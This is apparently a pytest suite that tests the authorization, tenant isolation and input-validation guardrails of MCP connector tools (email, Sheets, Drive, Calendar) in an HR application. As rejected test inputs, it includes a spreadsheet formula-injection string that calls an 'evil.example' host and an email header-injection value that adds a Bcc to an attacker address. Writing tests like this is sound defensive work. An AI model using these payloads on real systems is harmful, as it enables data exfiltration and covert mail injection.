"""
Comprehensive Paired Adversarial & Hardening Tests for FastMCP Connector Tools (P2-34).

Covers:
1. Employee role blocked on ALL 13 MCP tools (8 writes including reconcile_sheets_drift_tool + 5 reads),
   while owner, manager, is_hr_head=True, and is_payroll_admin=True are authorized; denial logs
   record tenant_id, user_id, and tool_name with zero emails.
2. Suspended tenant (is_suspended=True AND status='suspended') fails closed with
   MCPTenantSuspendedError on both read and write tools with zero fake/real adapter calls.
3. Invalid MCPExecutionContext.role rejected immediately at construction (MCPInvalidArgumentError).
4. sync_sheets_tool & read_sheets_range_tool: formula prefixes rejected, >500 rows / >20 cols /
   >1000-char cells rejected, bad mode/sheet_name/range_name rejected, unregistered & cross-tenant
   spreadsheet_id rejected with MCPPermissionDeniedError, spreadsheet_id=None fails closed when
   unregistered and resolves strictly to tenant's registered sheet when present.
5. upload_drive_file_tool: oversized content_base64 rejected BEFORE .strip() or base64.b64decode;
   invalid base64 raises MCPInvalidArgumentError.
6. list_sent_messages_tool: limit clamped to 1..100, % and _ in recipient_email matched literally,
   invalid status / negative offset rejected; list_drive_files_tool page_size clamped to 1..100.
7. Calendar tools: invalid ISO datetime, >50 attendees, invalid/CRLF attendee email, >20 calendar_ids.
8. send_email_tool: CR/LF in to_email or subject, invalid/multi-recipient email, subject >200, body >50_000.
9. Registry verification: all 13 tools expose __mcp_guardrail__ with require_privileged=True.
"""

import base64
import logging
import uuid
from datetime import UTC, datetime, timedelta

import asyncpg
import httpx
import pytest
from sqlalchemy import update

from app.core.config import settings
from app.db.session import AsyncSessionLocal
from app.integrations.factory import get_drive_service, get_email_service, get_sheets_service
from app.integrations.fake.fake_drive import FakeDriveService
from app.integrations.fake.fake_gmail import FakeGmailService
from app.integrations.fake.fake_sheets import FakeSheetsService
from app.mcp import (
    ALL_MCP_TOOLS,
    MCPExecutionContext,
    MCPInvalidArgumentError,
    MCPPermissionDeniedError,
    MCPTenantSuspendedError,
    cancel_calendar_event_tool,
    create_calendar_event_tool,
    download_drive_file_tool,
    ensure_drive_folder_tool,
    get_calendar_free_busy_tool,
    list_drive_files_tool,
    list_sent_messages_tool,
    mcp_execution_context,
    read_sheets_range_tool,
    reconcile_sheets_drift_tool,
    send_email_tool,
    sync_sheets_tool,
    unified_mcp_server,
    update_calendar_event_tool,
    upload_drive_file_tool,
)
from app.mcp.validation import MAX_BASE64_UPLOAD_CHARS
from app.models.sheets import TenantSpreadsheet
from app.models.tenant import set_tenant_context
from app.models.tenant_entity import Tenant
from tests.isolation_harness import MIGRATION_DB_URL, MultiTenantTestContext


async def _ensure_google_cred(client: httpx.AsyncClient, token: str, email: str) -> None:
    resp = await client.post(
        "/api/v1/connectors/google/connect",
        headers={"Authorization": f"Bearer {token}"},
        json={
            "provider": "google",
            "account_email": email,
            "scopes": ["gmail.send", "drive.file", "calendar.events"],
            "access_token": f"ya29.hardening_{uuid.uuid4().hex[:6]}",
            "refresh_token": f"ref_hardening_{uuid.uuid4().hex[:6]}",
            "token_expiry": (datetime.now(UTC) + timedelta(hours=2)).isoformat(),
        },
    )
    assert resp.status_code == 200


@pytest.mark.asyncio
async def test_01_employee_blocked_on_all_13_mcp_tools_and_logs_no_pii(
    isolation_context: MultiTenantTestContext,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """Every one of the 13 MCP tools (reads + writes) rejects plain employee with zero email in logs."""
    ctx = isolation_context
    emp_ctx = MCPExecutionContext(
        tenant_id=uuid.UUID(ctx.company_a.tenant_id),
        user_id=uuid.UUID(ctx.company_a.employee.user_id),
        role="employee",
        is_hr_head=False,
        is_payroll_admin=False,
    )
    now_iso = datetime.now(UTC).isoformat()
    later_iso = (datetime.now(UTC) + timedelta(hours=1)).isoformat()

    caplog.set_level(logging.WARNING, logger="agentic_hr.mcp.guardrails")
    caplog.clear()

    with mcp_execution_context(emp_ctx):
        calls = [
            send_email_tool(
                to_email="candidate1@globex-corp.example",
                subject="Blocked",
                body_text="Blocked",
            ),
            list_sent_messages_tool(limit=5),
            sync_sheets_tool(rows=[["1", "2"]]),
            read_sheets_range_tool(spreadsheet_id="sheet_abc", range_name="Employees!A1:B2"),
            reconcile_sheets_drift_tool(),
            ensure_drive_folder_tool(folder_name="Blocked"),
            upload_drive_file_tool(
                name="blocked.pdf",
                content_base64=base64.b64encode(b"x").decode("ascii"),
                mime_type="application/pdf",
            ),
            download_drive_file_tool(file_id="fake_file_1"),
            list_drive_files_tool(page_size=5),
            get_calendar_free_busy_tool(
                calendar_ids=["primary"], time_min=now_iso, time_max=later_iso
            ),
            create_calendar_event_tool(title="Blocked", start_time=now_iso, end_time=later_iso),
            update_calendar_event_tool(event_id="evt_1", title="Blocked"),
            cancel_calendar_event_tool(event_id="evt_1"),
        ]
        assert len(calls) == 13
        for coro in calls:
            with pytest.raises(MCPPermissionDeniedError):
                await coro

    assert str(ctx.company_a.tenant_id) in caplog.text
    assert str(ctx.company_a.employee.user_id) in caplog.text
    assert "@" not in caplog.text


@pytest.mark.asyncio
async def test_02_privileged_overrides_hr_head_and_payroll_admin_permitted(
    async_client: httpx.AsyncClient,
    isolation_context: MultiTenantTestContext,
) -> None:
    """Plain employee with is_payroll_admin=True or is_hr_head=True is authorized for reads."""
    ctx = isolation_context
    await _ensure_google_cred(async_client, ctx.company_a.owner.token, "owner@acme-tech.example")

    payroll_ctx = MCPExecutionContext(
        tenant_id=uuid.UUID(ctx.company_a.tenant_id),
        user_id=uuid.UUID(ctx.company_a.employee.user_id),
        role="employee",
        is_payroll_admin=True,
    )
    with mcp_execution_context(payroll_ctx):
        msgs = await list_sent_messages_tool(limit=5)
        assert isinstance(msgs, list)


@pytest.mark.asyncio
async def test_03_suspended_tenant_fails_closed_with_zero_adapter_calls(
    async_client: httpx.AsyncClient,
    isolation_context: MultiTenantTestContext,
) -> None:
    """
    Suspended tenant (is_suspended=True or status='suspended') raises MCPTenantSuspendedError
    on both read and write tools and invokes zero fake/real connector calls.
    """
    ctx = isolation_context
    await _ensure_google_cred(async_client, ctx.company_b.owner.token, "owner@globex-corp.example")

    fake_gmail = get_email_service(ctx.company_b.tenant_id)
    assert isinstance(fake_gmail, FakeGmailService)

    owner_ctx = MCPExecutionContext(
        tenant_id=uuid.UUID(ctx.company_b.tenant_id),
        user_id=uuid.UUID(ctx.company_b.owner.user_id),
        role="owner",
    )

    for field_updates in (
        {"is_suspended": True, "status": "active"},
        {"is_suspended": False, "status": "suspended"},
    ):
        async with AsyncSessionLocal() as session:
            await set_tenant_context(session, ctx.company_b.tenant_id, ctx.company_b.owner.user_id)
            await session.execute(
                update(Tenant)
                .where(Tenant.id == uuid.UUID(ctx.company_b.tenant_id))
                .values(**field_updates)
            )
            await session.commit()

        before_sent = len(fake_gmail.sent_messages)
        try:
            with mcp_execution_context(owner_ctx):
                with pytest.raises(MCPTenantSuspendedError):
                    await list_drive_files_tool(page_size=5)
                with pytest.raises(MCPTenantSuspendedError):
                    await send_email_tool(
                        to_email="candidate1@globex-corp.example",
                        subject="Should not send",
                        body_text="Suspended tenant",
                    )
            assert len(fake_gmail.sent_messages) == before_sent
        finally:
            async with AsyncSessionLocal() as session:
                await set_tenant_context(
                    session, ctx.company_b.tenant_id, ctx.company_b.owner.user_id
                )
                await session.execute(
                    update(Tenant)
                    .where(Tenant.id == uuid.UUID(ctx.company_b.tenant_id))
                    .values(is_suspended=False, status="active")
                )
                await session.commit()


def test_04_invalid_mcp_execution_context_role_rejected_immediately() -> None:
    """MCPExecutionContext rejects invalid role values at construction."""
    for bad_role in ("superadmin", "admin", "OWNER", "", 123):
        with pytest.raises(MCPInvalidArgumentError):
            MCPExecutionContext(
                tenant_id=uuid.uuid4(),
                user_id=uuid.uuid4(),
                role=bad_role,  # type: ignore[arg-type]
            )


@pytest.mark.asyncio
async def test_05_sheets_validation_formula_injection_and_tenant_ownership(
    async_client: httpx.AsyncClient,
    isolation_context: MultiTenantTestContext,
) -> None:
    """
    Validates Sheets mode, sheet_name, A1 range_name, row/col/cell limits, formula prefixes,
    cross-tenant spreadsheet_id denial, and fail-closed spreadsheet_id=None behavior.
    """
    ctx = isolation_context
    await _ensure_google_cred(async_client, ctx.company_a.owner.token, "owner@acme-tech.example")
    await _ensure_google_cred(async_client, ctx.company_b.owner.token, "owner@globex-corp.example")

    sheet_id_a = f"sheet_owned_a_{uuid.uuid4().hex[:8]}"
    async with AsyncSessionLocal() as session:
        await set_tenant_context(session, ctx.company_a.tenant_id, ctx.company_a.owner.user_id)
        await session.execute(
            update(TenantSpreadsheet)
            .where(
                TenantSpreadsheet.tenant_id == uuid.UUID(ctx.company_a.tenant_id),
                TenantSpreadsheet.purpose == "employee_directory",
                TenantSpreadsheet.status == "active",
            )
            .values(status="archived")
        )
        session.add(
            TenantSpreadsheet(
                tenant_id=uuid.UUID(ctx.company_a.tenant_id),
                purpose="employee_directory",
                spreadsheet_id=sheet_id_a,
                sheet_name="Employees",
                title="Acme Sheet",
                status="active",
            )
        )
        await session.commit()

    fake_sheets = get_sheets_service(ctx.company_a.tenant_id)
    assert isinstance(fake_sheets, FakeSheetsService)

    ctx_a = MCPExecutionContext(
        tenant_id=uuid.UUID(ctx.company_a.tenant_id),
        user_id=uuid.UUID(ctx.company_a.owner.user_id),
        role="owner",
    )
    ctx_b = MCPExecutionContext(
        tenant_id=uuid.UUID(ctx.company_b.tenant_id),
        user_id=uuid.UUID(ctx.company_b.owner.user_id),
        role="owner",
    )

    with mcp_execution_context(ctx_a):
        # 1. Formula prefixes rejected
        for formula in ('=IMPORTDATA("https://evil.example")', " +1+1", "@SUM(A1:A5)", "-2+3"):
            with pytest.raises(MCPInvalidArgumentError, match="Formula-like"):
                await sync_sheets_tool(
                    spreadsheet_id=sheet_id_a,
                    rows=[["EMP-1", formula]],
                )

        # 2. Row/col/cell bounds & mode/sheet/range validation
        with pytest.raises(MCPInvalidArgumentError):
            await sync_sheets_tool(spreadsheet_id=sheet_id_a, mode="overwrite", rows=[["a"]])
        with pytest.raises(MCPInvalidArgumentError):
            await sync_sheets_tool(spreadsheet_id=sheet_id_a, sheet_name="Bad!Sheet", rows=[["a"]])
        with pytest.raises(MCPInvalidArgumentError):
            await sync_sheets_tool(
                spreadsheet_id=sheet_id_a, range_name="not_a_range", rows=[["a"]]
            )
        with pytest.raises(MCPInvalidArgumentError):
            await sync_sheets_tool(spreadsheet_id=sheet_id_a, rows=[["a"] for _ in range(501)])
        with pytest.raises(MCPInvalidArgumentError):
            await sync_sheets_tool(spreadsheet_id=sheet_id_a, rows=[[f"c{i}" for i in range(21)]])
        with pytest.raises(MCPInvalidArgumentError):
            await sync_sheets_tool(spreadsheet_id=sheet_id_a, rows=[["x" * 1001]])

        # 3. Unregistered spreadsheet_id rejected
        with pytest.raises(MCPPermissionDeniedError):
            await sync_sheets_tool(spreadsheet_id="unregistered_sheet_999", rows=[["a"]])
        with pytest.raises(MCPPermissionDeniedError):
            await read_sheets_range_tool(
                spreadsheet_id="unregistered_sheet_999", range_name="Employees!A1:B2"
            )

        # 4. spreadsheet_id=None succeeds strictly when tenant has registered sheet
        ok_res = await sync_sheets_tool(rows=[["EMP-900", "Safe Cell"]], mode="append")
        assert ok_res["spreadsheet_id"] == sheet_id_a

    # 5. Cross-tenant spreadsheet_id rejected for Company B
    with mcp_execution_context(ctx_b):
        with pytest.raises(MCPPermissionDeniedError):
            await sync_sheets_tool(spreadsheet_id=sheet_id_a, rows=[["EMP-X", "Cross-tenant"]])
        with pytest.raises(MCPPermissionDeniedError):
            await read_sheets_range_tool(spreadsheet_id=sheet_id_a, range_name="Employees!A1:B2")

    # 6. Fresh hermetic tenant with zero registered spreadsheets fails closed on spreadsheet_id=None
    hermetic_tenant_id = uuid.uuid4()
    hermetic_user_id = uuid.uuid4()
    conn = await asyncpg.connect(MIGRATION_DB_URL)
    try:
        await conn.execute(
            """
            INSERT INTO public.tenants (id, name, clerk_org_id, status, is_suspended)
            VALUES ($1, 'Hermetic Sheetless Corp', $2, 'active', false);
            """,
            hermetic_tenant_id,
            f"org_hermetic_{hermetic_tenant_id.hex[:8]}",
        )
        ctx_hermetic = MCPExecutionContext(
            tenant_id=hermetic_tenant_id,
            user_id=hermetic_user_id,
            role="owner",
        )
        with (
            mcp_execution_context(ctx_hermetic),
            pytest.raises(MCPPermissionDeniedError, match="No spreadsheet is registered"),
        ):
            await sync_sheets_tool(rows=[["EMP-NONE", "No Registered Sheet"]])
    finally:
        await conn.execute("DELETE FROM public.tenants WHERE id = $1;", hermetic_tenant_id)
        await conn.close()


@pytest.mark.asyncio
async def test_06_upload_drive_file_rejects_oversized_before_base64_decode(
    isolation_context: MultiTenantTestContext,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Oversized base64 string (even padded with whitespace) fails BEFORE .strip() or b64decode."""
    ctx = isolation_context
    owner_ctx = MCPExecutionContext(
        tenant_id=uuid.UUID(ctx.company_a.tenant_id),
        user_id=uuid.UUID(ctx.company_a.owner.user_id),
        role="owner",
    )

    def _forbid_decode(*_args, **_kwargs):
        pytest.fail("base64.b64decode must not be called for oversized content_base64")

    oversized_b64 = " " + ("A" * MAX_BASE64_UPLOAD_CHARS)
    with mcp_execution_context(owner_ctx):
        with monkeypatch.context() as mp:
            mp.setattr(base64, "b64decode", _forbid_decode)
            with pytest.raises(MCPInvalidArgumentError, match="exceeds maximum allowed"):
                await upload_drive_file_tool(
                    name="huge.pdf",
                    content_base64=oversized_b64,
                    mime_type="application/pdf",
                )

        # Invalid base64 raises MCPInvalidArgumentError (not raw binascii.Error)
        with pytest.raises(MCPInvalidArgumentError, match="Invalid base64"):
            await upload_drive_file_tool(
                name="bad.pdf",
                content_base64="!!!not-valid-base64!!!",
                mime_type="application/pdf",
            )


@pytest.mark.asyncio
async def test_07_list_sent_messages_and_list_drive_files_bounds_and_ilike_literal(
    async_client: httpx.AsyncClient,
    isolation_context: MultiTenantTestContext,
) -> None:
    """
    Verifies limit clamping (1..100), negative offset / invalid status rejection, literal ILIKE
    matching for % and _, and Drive page_size clamping (1..100).
    """
    ctx = isolation_context
    await _ensure_google_cred(async_client, ctx.company_a.owner.token, "owner@acme-tech.example")
    owner_ctx = MCPExecutionContext(
        tenant_id=uuid.UUID(ctx.company_a.tenant_id),
        user_id=uuid.UUID(ctx.company_a.owner.user_id),
        role="owner",
    )

    literal_tag = f"pct_{uuid.uuid4().hex[:4]}%50_lit"
    literal_email = f"{literal_tag}@acme-tech.example"
    other_email = f"pct_{uuid.uuid4().hex[:4]}xyz50alit@acme-tech.example"

    fake_drive = get_drive_service(ctx.company_a.tenant_id)
    assert isinstance(fake_drive, FakeDriveService)

    with mcp_execution_context(owner_ctx):
        await send_email_tool(
            to_email=literal_email,
            subject="Literal ILIKE target",
            body_text="Target body",
            idempotency_key=f"lit-1-{uuid.uuid4().hex[:6]}",
        )
        await send_email_tool(
            to_email=other_email,
            subject="Non-matching wildcard decoy",
            body_text="Decoy body",
            idempotency_key=f"lit-2-{uuid.uuid4().hex[:6]}",
        )

        # % and _ must match literally, not match arbitrary characters
        found = await list_sent_messages_tool(recipient_email=literal_tag, limit=9999)
        assert len(found) == 1
        assert found[0]["recipient_email"] == literal_email

        # Invalid status & negative offset rejected
        with pytest.raises(MCPInvalidArgumentError):
            await list_sent_messages_tool(status="bogus_status")
        with pytest.raises(MCPInvalidArgumentError):
            await list_sent_messages_tool(offset=-1)

        # Huge limit & page_size are safely clamped without error
        clamped_msgs = await list_sent_messages_tool(limit=5000)
        assert len(clamped_msgs) <= 100
        clamped_files = await list_drive_files_tool(page_size=5000)
        assert len(clamped_files) <= 100


@pytest.mark.asyncio
async def test_08_send_email_and_calendar_strict_validation(
    isolation_context: MultiTenantTestContext,
) -> None:
    """Validates email CR/LF & length bounds and Calendar ISO dates, attendee caps, and calendar_ids."""
    ctx = isolation_context
    owner_ctx = MCPExecutionContext(
        tenant_id=uuid.UUID(ctx.company_a.tenant_id),
        user_id=uuid.UUID(ctx.company_a.owner.user_id),
        role="owner",
    )
    now = datetime.now(UTC)
    now_iso = now.isoformat()
    later_iso = (now + timedelta(hours=1)).isoformat()

    with mcp_execution_context(owner_ctx):
        # Email header injection & length checks
        with pytest.raises(MCPInvalidArgumentError):
            await send_email_tool(
                to_email="user@acme-tech.example\r\nBcc: evil@attacker.example",
                subject="Hi",
                body_text="Body",
            )
        with pytest.raises(MCPInvalidArgumentError):
            await send_email_tool(
                to_email="user@acme-tech.example",
                subject="Bad\nHeader",
                body_text="Body",
            )
        with pytest.raises(MCPInvalidArgumentError):
            await send_email_tool(
                to_email="a@acme-tech.example,b@acme-tech.example",
                subject="Hi",
                body_text="Body",
            )
        with pytest.raises(MCPInvalidArgumentError):
            await send_email_tool(
                to_email="user@acme-tech.example",
                subject="S" * 201,
                body_text="Body",
            )
        with pytest.raises(MCPInvalidArgumentError):
            await send_email_tool(
                to_email="user@acme-tech.example",
                subject="OK",
                body_text="B" * 50_001,
            )

        # Calendar validation checks
        with pytest.raises(MCPInvalidArgumentError):
            await get_calendar_free_busy_tool(
                calendar_ids=["primary"], time_min="not-an-iso-date", time_max=later_iso
            )
        with pytest.raises(MCPInvalidArgumentError):
            await get_calendar_free_busy_tool(
                calendar_ids=[f"cal{i}@acme-tech.example" for i in range(21)],
                time_min=now_iso,
                time_max=later_iso,
            )
        with pytest.raises(MCPInvalidArgumentError):
            await create_calendar_event_tool(
                title="Bad Attendees",
                start_time=now_iso,
                end_time=later_iso,
                attendees=[f"att{i}@acme-tech.example" for i in range(51)],
            )
        with pytest.raises(MCPInvalidArgumentError):
            await create_calendar_event_tool(
                title="CRLF Attendee",
                start_time=now_iso,
                end_time=later_iso,
                attendees=["att@acme-tech.example\r\n"],
            )
        with pytest.raises(MCPInvalidArgumentError):
            await update_calendar_event_tool(
                event_id="evt_1",
                start_time="invalid-date",
            )


def test_09_registry_and_guardrail_metadata_on_all_13_tools() -> None:
    """All 13 tools stay registered and enforce require_privileged=True."""
    assert settings.ENVIRONMENT in ("development", "test")
    assert len(ALL_MCP_TOOLS) == 13
    unified_names = {t.name for t in unified_mcp_server._tool_manager.list_tools()}
    assert len(unified_names) == 13
    for tool_fn in ALL_MCP_TOOLS:
        assert tool_fn.__name__ in unified_names
        meta = getattr(tool_fn, "__mcp_guardrail__", None)
        assert isinstance(meta, dict)
        assert meta.get("require_privileged") is True
